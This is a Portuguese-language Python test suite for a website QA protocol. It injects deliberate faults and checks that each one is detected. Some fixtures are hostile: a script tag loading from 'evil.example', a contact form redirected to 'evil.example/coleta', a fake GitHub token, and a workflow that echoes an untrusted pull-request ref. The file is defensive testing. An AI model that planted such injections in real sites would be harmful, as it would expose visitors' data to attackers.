#!/usr/bin/env python3
"""Testes do próprio protocolo VWQS: cada falha intencional DEVE ser detectada.

Rodar: python3 tools/vwqs/testes/test_vwqs.py
O protocolo só é considerado válido se estes testes passarem (e o relatório não deve
ser lido como "tudo certo" só porque o qa.py executou sem erro).
"""
import copy, datetime, json, pathlib, shutil, subprocess, sys, tempfile, unittest

AQUI = pathlib.Path(__file__).resolve().parent
sys.path.insert(0, str(AQUI.parent))
import qa  # noqa: E402
import monitor  # noqa: E402,F401

RAIZ = AQUI.parent.parent.parent
HOJE = datetime.date(2026, 12, 5)


def chave(a):
    return (a["id"], a["severidade"], a["mensagem"], a["onde"])


class Base(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.TemporaryDirectory()
        cls.molde = pathlib.Path(cls.tmp.name) / "molde"
        shutil.copytree(RAIZ, cls.molde, ignore=shutil.ignore_patterns(".git", "__pycache__", "node_modules"))
        # a regra de cantos do qa.py lê identidade.css, que o site não usa mais: o arquivo existe só no molde, com a moldura de celular da exceção aprovada
        (cls.molde / "assets" / "identidade.css").write_text(".vitrine .fone{border-radius:26px}\n", encoding="utf-8")
        cls.base = qa.run(cls.molde, hoje=HOJE)

    @classmethod
    def tearDownClass(cls):
        cls.tmp.cleanup()

    def copia(self):
        t = tempfile.TemporaryDirectory()
        self.addCleanup(t.cleanup)
        d = pathlib.Path(t.name) / "s"
        shutil.copytree(self.molde, d)
        return d

    def novos(self, ctx):
        antigos = {chave(a) for a in self.base.achados}
        return [a for a in ctx.achados if chave(a) not in antigos]

    def exige(self, mut, id, sev, **kw):
        d = self.copia()
        mut(d)
        ctx = qa.run(d, hoje=HOJE, **kw)
        achou = [a for a in self.novos(ctx) if a["id"] == id and a["severidade"] == sev]
        self.assertTrue(achou, f"{id}/{sev} não detectado; novos: {[(a['id'], a['severidade']) for a in self.novos(ctx)]}")
        if sev in ("critico", "alto"):
            self.assertFalse(qa.veredito(ctx)[0], "alteração indevida foi aprovada")


def ler(d, rel):
    return (d / rel).read_text(encoding="utf-8")


def gravar(d, rel, txt):
    (d / rel).write_text(txt, encoding="utf-8")


def sub(rel, antigo, novo, vezes=1):
    def f(d):
        t = ler(d, rel)
        assert antigo in t, f"molde de teste desatualizado: {antigo!r} não está em {rel}"
        gravar(d, rel, t.replace(antigo, novo, vezes))
    return f


def todas(antigo, novo):
    def f(d):
        for p in d.rglob("index.html"):
            if "tools" in p.parts:
                continue
            t = p.read_text(encoding="utf-8")
            if antigo in t:
                p.write_text(t.replace(antigo, novo), encoding="utf-8")
    return f


class TestLinhaDeBase(Base):
    def test_site_atual_sem_critico_nem_alto(self):
        ok, bloq = qa.veredito(self.base)
        self.assertTrue(ok, f"o site atual deveria estar aprovado; bloqueios: {bloq}")


class TestFalhasIntencionais(Base):
    def test_seguranca(self):
        self.exige(sub("index.html", '<meta http-equiv="Content-Security-Policy"', '<meta name="x-removido"'), "SEC-01", "critico")
        self.exige(sub("index.html", "script-src 'self';", "script-src 'self' 'unsafe-eval';"), "SEC-01", "critico")
        self.exige(sub("index.html", "</body>", '<script src="https://evil.example/x.js"></script></body>'), "SEC-02", "critico")
        self.exige(lambda d: gravar(d, "assets/x.js", "var t=gtag('config','G-1');"), "LGPD-01", "critico")
        self.exige(lambda d: gravar(d, "assets/y.js", "localStorage.setItem('a','1');"), "LGPD-01", "alto")
        self.exige(lambda d: gravar(d, "notas.txt", "token=" + "ghp_" + "a" * 36), "SEC-03", "critico")
        self.exige(sub("contato/index.html", 'action="https://wa.me/559981816552"', 'action="https://evil.example/coleta"'), "SEC-04", "critico")
        self.exige(todas('rel="noopener noreferrer"', ""), "LINK-02", "alto")
        self.exige(lambda d: gravar(d, "chave.pem", "x"), "SEC-05", "alto")

    def test_cadeia_de_dependencias(self):
        wf = "name: x\non: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: acme/acao@v1\n"
        self.exige(lambda d: gravar(d, ".github/workflows/novo.yml", wf), "SUP-01", "alto")
        self.exige(lambda d: gravar(d, ".github/workflows/novo.yml", "permissions:\n  contents: read\n" + wf), "SUP-02", "alto")
        self.exige(lambda d: gravar(d, ".github/workflows/novo.yml", "permissions:\n  contents: read\non: pull_request_target\njobs:\n  a:\n    steps:\n      - run: echo ${{ github.event.pull_request.head.ref }}\n"), "SUP-01", "critico")
        self.exige(lambda d: gravar(d, ".github/dependabot.yml", "version: 2\nupdates: []\n"), "SUP-02", "alto")
        self.exige(lambda d: (d / "logo-branco.svg").write_text("<svg/>"), "SUP-03", "alto")
        self.exige(lambda d: (d / "fontes" / "Inter_400Regular.woff2").write_bytes(b"x"), "SUP-03", "alto")

    def test_marca(self):
        css = lambda t: (lambda d: gravar(d, "assets/identidade.css", t + "\n"))
        self.exige(css("body{font-family:'Comic Sans MS'}"), "MARCA-01", "alto")
        self.exige(css("h1{color:#ff00aa}"), "MARCA-02", "medio")
        self.exige(css(".z{border-radius:30px}"), "MARCA-02", "medio")
        self.exige(css("p{color:#808890}"), "MARCA-02", "medio")
        self.exige(todas("/logo-branco.svg", "/x.svg"), "MARCA-01", "alto")

    def test_acessibilidade(self):
        self.exige(lambda d: gravar(d, "index.html", ler(d, "index.html").replace('<h1', '<h2').replace('</h1>', '</h2>')), "A11Y-01", "alto")
        self.exige(sub("sobre/index.html", 'lang="pt-BR"', 'lang="en"'), "A11Y-01", "alto")
        self.exige(sub("sobre/index.html", "</main>", '<img src="/logo-cor.svg" width="10" height="10"></main>'), "A11Y-01", "alto")
        self.exige(sub("contato/index.html", '<label>Seu nome<input name="Nome"', '<span>Seu nome</span><input name="Nome"'), "A11Y-01", "alto")
        self.exige(sub("sobre/index.html", "</main>", '<button></button></main>'), "A11Y-01", "alto")

    def test_contraste_wcag_vs_padrao_interno(self):
        self.assertLess(qa.razao("#777777", "#FFFFFF"), 4.5)
        cfg = json.loads((AQUI.parent / "config.json").read_text())
        ruim = copy.deepcopy(cfg)
        ruim["contraste"]["pares"].append({"nome": "cinza claro sobre branco", "fg": "#999999", "bg": "#FFFFFF"})
        d = self.copia()
        ctx = qa.run(d, hoje=HOJE, cfg=ruim)
        self.assertTrue([a for a in self.novos(ctx) if a["id"] == "A11Y-02" and a["severidade"] == "alto" and "WCAG" in a["norma"]])
        # passa a WCAG, mas não o padrão interno: nunca pode virar bloqueio legal
        medio = copy.deepcopy(cfg)
        medio["contraste"]["pares"] = [{"nome": "par 5:1", "fg": "#767676", "bg": "#FFFFFF"}]
        ctx = qa.run(d, hoje=HOJE, cfg=medio)
        sev = {a["severidade"] for a in ctx.achados if a["id"] == "A11Y-02"}
        self.assertEqual(sev, {"baixo"})

    def test_seo_e_conteudo(self):
        self.exige(lambda d: (d / "google1adf00fbc99fa30d.html").unlink(), "SEO-01", "critico")
        self.exige(lambda d: gravar(d, "sitemap.xml", ler(d, "sitemap.xml").replace("<loc>https://voluen.com.br/sobre/</loc>", "")), "SEO-01", "alto")
        self.exige(lambda d: gravar(d, "robots.txt", "User-agent: *\nDisallow: /\n"), "SEO-01", "critico")
        self.exige(todas('<link rel="canonical"', '<link rel="alternate"'), "SEO-02", "alto")
        self.exige(sub("sobre/index.html", "</main>", "<p>Nossos clientes confiam na Voluen.</p></main>"), "CONT-01", "critico")
        self.exige(sub("sobre/index.html", "</main>", "<p>Temos parceria com a Prefeitura de Imperatriz.</p></main>"), "CONT-01", "critico")

    def test_desempenho_e_codigo(self):
        self.exige(lambda d: (d / "img" / "pesada.jpg").write_bytes(b"0" * 700_000), "DES-01", "alto")
        self.exige(lambda d: gravar(d, "assets/casca.css", ler(d, "assets/casca.css") + "\n.a{color:red"), "BUILD-02", "alto")
        self.exige(lambda d: gravar(d, "assets/x.js", "function ("), "BUILD-02", "alto")

    def test_regressao_e_build(self):
        self.exige(lambda d: shutil.rmtree(d / "sobre"), "REG-01", "critico")
        self.exige(sub("index.html", "Tecnologia e inteligência", "Soluções", 99), "REG-01", "critico")
        self.exige(sub("contato/index.html", 'name="Nome"', 'name="Outro"'), "REG-01", "critico")
        self.exige(lambda d: (d / "tools" / "vwqs" / "dados" / "inventario.json").unlink(), "REG-01", "critico")
        self.exige(sub("sobre/index.html", "Princípios", "Princípios alterados", 1), "BUILD-01", "critico")
        self.exige(lambda d: (d / "privacidade" / "index.html").unlink(), "LGPD-02", "critico")
        self.exige(todas('href="/privacidade/"', 'href="/sobre/"'), "LGPD-02", "alto")


class TestGovernanca(Base):
    # as dispensas em vigor no site continuam valendo; o teste só acrescenta as suas
    ARQ = RAIZ / "tools" / "vwqs" / "dados" / "excecoes.json"
    do_site = json.loads(ARQ.read_text(encoding="utf-8"))["dispensas"] if ARQ.exists() else []

    def dados(self, d, lista):
        gravar(d, "tools/vwqs/dados/excecoes.json", json.dumps({"dispensas": self.do_site + lista}))

    def falha_alta(self, d):
        gravar(d, "assets/y.js", "localStorage.setItem('a','1');")

    def test_dispensa_valida_libera_alto(self):
        d = self.copia()
        self.falha_alta(d)
        self.dados(d, [{"id": "LGPD-01", "escopo": "y.js", "justificativa": "preferência de tema, estritamente necessária", "aprovador": "Dono do site", "prazo": "2026-12-31"}])
        ctx = qa.run(d, hoje=HOJE)
        self.assertTrue(qa.veredito(ctx)[0])
        self.assertTrue(any(a.get("dispensado") for a in ctx.achados))

    def test_dispensa_vencida_ou_incompleta_nao_vale(self):
        for e in ({"id": "LGPD-01", "escopo": "y.js", "justificativa": "x", "aprovador": "A", "prazo": "2026-12-01"},
                  {"id": "LGPD-01", "escopo": "y.js", "justificativa": "x", "aprovador": "", "prazo": "2026-12-31"},
                  {"id": "LGPD-01", "escopo": "y.js", "justificativa": "", "aprovador": "A", "prazo": "2026-12-31"},
                  {"id": "LGPD-01", "escopo": "y.js", "justificativa": "x", "aprovador": "A", "prazo": "amanhã"}):
            d = self.copia()
            self.falha_alta(d)
            self.dados(d, [e])
            ctx = qa.run(d, hoje=HOJE)
            self.assertFalse(qa.veredito(ctx)[0], f"dispensa inválida liberou o PR: {e}")
            self.assertTrue([a for a in ctx.achados if a["id"] == "GOV-01"])

    def test_critico_nunca_e_dispensado(self):
        d = self.copia()
        gravar(d, "assets/x.js", "var t=gtag('config','G-1');")
        self.dados(d, [{"id": "LGPD-01", "escopo": "x.js", "justificativa": "quero", "aprovador": "A", "prazo": "2026-12-31"}])
        ctx = qa.run(d, hoje=HOJE)
        self.assertFalse(qa.veredito(ctx)[0])
        self.assertTrue([a for a in ctx.achados if a["id"] == "GOV-01" and "crítico" in a["mensagem"]])


class TestProtecaoDoProtocolo(unittest.TestCase):
    def test_comparador_barra_enfraquecimento(self):
        base = qa.listar()
        igual = copy.deepcopy(base)
        self.assertEqual(qa.comparar_dicts(base, igual) if hasattr(qa, "comparar_dicts") else self._cmp(base, igual), [])
        removido = copy.deepcopy(base)
        del removido["checks"]["SEC-01"]
        self.assertTrue(self._cmp(base, removido))
        rebaixado = copy.deepcopy(base)
        rebaixado["checks"]["SEC-01"]["severidade_max"] = "baixo"
        self.assertTrue(self._cmp(base, rebaixado))
        afrouxado = copy.deepcopy(base)
        afrouxado["config"]["contraste"]["wcag_texto_normal"] = 3.0
        self.assertTrue(self._cmp(base, afrouxado))
        menos_res = copy.deepcopy(base)
        menos_res["config"]["resolucoes"] = [390]
        self.assertTrue(self._cmp(base, menos_res))

    def _cmp(self, a, b):
        with tempfile.TemporaryDirectory() as t:
            pa, pb = pathlib.Path(t) / "a.json", pathlib.Path(t) / "b.json"
            pa.write_text(json.dumps(a)), pb.write_text(json.dumps(b))
            return qa.comparar(str(pa), str(pb))

    def test_todas_as_verificacoes_estao_registradas(self):
        for v in qa.VERIFICADORES:
            self.assertTrue(callable(v))
        self.assertGreaterEqual(len(qa.CHECKS), 30)


class TestVeredito(unittest.TestCase):
    """O veredito do CI não pode ser pulado quando uma etapa obrigatória falha antes dele."""

    def setUp(self):
        self.wf = (RAIZ / ".github" / "workflows" / "qa.yml").read_text(encoding="utf-8")

    def test_veredito_roda_sempre_e_olha_todas_as_etapas(self):
        final = self.wf[self.wf.index("- name: Resultado final"):]
        self.assertIn("!cancelled()", final.split("run:")[0], "veredito deve rodar mesmo após falha anterior")
        for ref in ("STATUS_QA", "steps.comparar.outcome", "steps.testes.outcome"):
            self.assertIn(ref, final, f"veredito ignora {ref}")
        self.assertIn("exit 1", final)

    def test_testes_do_protocolo_rodam_mesmo_se_etapa_anterior_falhar(self):
        bloco = self.wf[self.wf.index("- name: Testes do próprio protocolo"):self.wf.index("- name: Resultado final")]
        self.assertIn("!cancelled()", bloco)

    def test_nenhuma_etapa_obrigatoria_tolera_falha(self):
        self.assertNotIn("continue-on-error", self.wf)


class TestExcecaoCanto(Base):
    """A exceção de canto do celular vale SÓ para `.vitrine .fone` com 26px (estático e navegador)."""
    SEL = ".vitrine .fone"

    def achados_raio(self, ctx):
        return [a for a in ctx.achados if a["id"] == "MARCA-02" and "Canto arredondado" in a["mensagem"]]

    def com_css(self, extra):
        d = self.copia()
        gravar(d, "assets/identidade.css", ler(d, "assets/identidade.css") + extra + "\n")
        return qa.run(d, hoje=HOJE)

    def cfg_com(self, mut):
        cfg = copy.deepcopy(qa.carregar_json(qa.AQUI / "config.json"))
        mut(cfg["marca"]["excecoes_cantos"])
        return qa.run(self.molde, hoje=HOJE, cfg=cfg)

    def test_celular_autorizado_nao_gera_apontamento_mas_aparece_no_relatorio(self):
        self.assertEqual(self.achados_raio(self.base), [])
        self.assertEqual([u["seletor"] for u in self.base.excecoes_cantos_usadas], [self.SEL])
        rel = qa.relatorio(self.base, self.molde)
        self.assertIn("Exceções aprovadas", rel)
        self.assertIn(self.SEL, rel)

    def test_mesmo_raio_em_outro_seletor_continua_apontado(self):
        for css in (".cartao{border-radius:26px}", ".topo .vitrine .fone{border-radius:26px}",
                    ".vitrine .fone img{border-radius:26px}", ".vitrine .fone.x{border-radius:26px}"):
            ctx = self.com_css(css)
            self.assertTrue(self.achados_raio(ctx), f"exceção vazou para: {css}")

    def test_seletor_autorizado_com_outro_raio_continua_apontado(self):
        ctx = self.com_css(".vitrine .fone{border-radius:40px}")
        self.assertTrue(any("(40px)" in a["mensagem"] for a in self.achados_raio(ctx)))

    def test_lista_de_seletores_nao_herda_a_excecao(self):
        ctx = self.com_css(".vitrine .fone, .cartao{border-radius:26px}")
        self.assertTrue(self.achados_raio(ctx))

    def test_excecao_incompleta_ou_ampla_nao_vale_e_reprova(self):
        casos = [lambda l: l[0].pop("aprovador"), lambda l: l[0].pop("justificativa"), lambda l: l[0].pop("data_aprovacao"),
                 lambda l: l[0].update(seletor="*"), lambda l: l[0].update(seletor="figure"),
                 lambda l: l[0].update(seletor=".a, .b"), lambda l: l[0].update(raio_px=2)]
        for mut in casos:
            ctx = self.cfg_com(mut)
            self.assertTrue([a for a in ctx.achados if a["id"] == "MARCA-04" and a["severidade"] == "alto"], "exceção inválida passou")
            self.assertTrue(self.achados_raio(ctx), "exceção inválida foi aplicada")
            self.assertFalse(qa.veredito(ctx)[0])

    def test_navegador_decisao_so_para_seletor_e_raio_exatos(self):
        exc = [{"seletor": self.SEL, "raio_px": 26}]
        script = ("const {decidirCanto:d}=require(process.argv[1]);const E=JSON.parse(process.argv[2]);"
                  "const r=[d(26,[true],E,4).tipo,d(26,[false],E,4).tipo,d(40,[true],E,4).tipo,d(8,[false],E,4).tipo,d(2,[false],E,4).tipo,d(26,[true,true],E,4).tipo];"
                  "console.log(JSON.stringify(r))")
        out = subprocess.run(["node", "-e", script, str(qa.AQUI / "excecoes.js"), json.dumps(exc)], capture_output=True, text=True)
        self.assertEqual(out.returncode, 0, out.stderr)
        self.assertEqual(json.loads(out.stdout), ["excecao", "achado", "achado", "achado", "ok", "excecao"])

    def test_navegador_usa_a_decisao_pura_e_a_config(self):
        js = (qa.AQUI / "navegador.js").read_text(encoding="utf-8")
        self.assertIn("require('./excecoes.js')", js)
        self.assertIn("decidirCanto(", js)
        self.assertIn("CFG.marca.excecoes_cantos", js)
        self.assertIn("el.matches(e.seletor)", js)


class TestMonitor(Base):
    def servir(self, d):
        import functools, http.server, threading
        h = functools.partial(http.server.SimpleHTTPRequestHandler, directory=str(d))
        h.log_message = lambda *a, **k: None
        srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), h)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        self.addCleanup(srv.shutdown)
        return f"http://127.0.0.1:{srv.server_address[1]}"

    def test_monitor_aprova_site_saudavel_e_reprova_queda(self):
        import monitor
        base = self.servir(self.molde)
        res = monitor.verificar(base, checar_ssl=False, checar_app=False, checar_mx=False)
        self.assertFalse([m for n, m in res if n == "critico"], res)
        d = self.copia()
        shutil.rmtree(d / "sobre")
        res = monitor.verificar(self.servir(d), checar_ssl=False, checar_app=False, checar_mx=False)
        self.assertTrue([m for n, m in res if n == "critico" and "/sobre/" in m], res)
        gravar(d, "contato/index.html", ler(d, "contato/index.html").replace('id="formulario"', 'id="x"'))
        res = monitor.verificar(self.servir(d), checar_ssl=False, checar_app=False, checar_mx=False)
        self.assertTrue([m for n, m in res if n == "critico" and "Formulário" in m], res)


if __name__ == "__main__":
    unittest.main(verbosity=2)
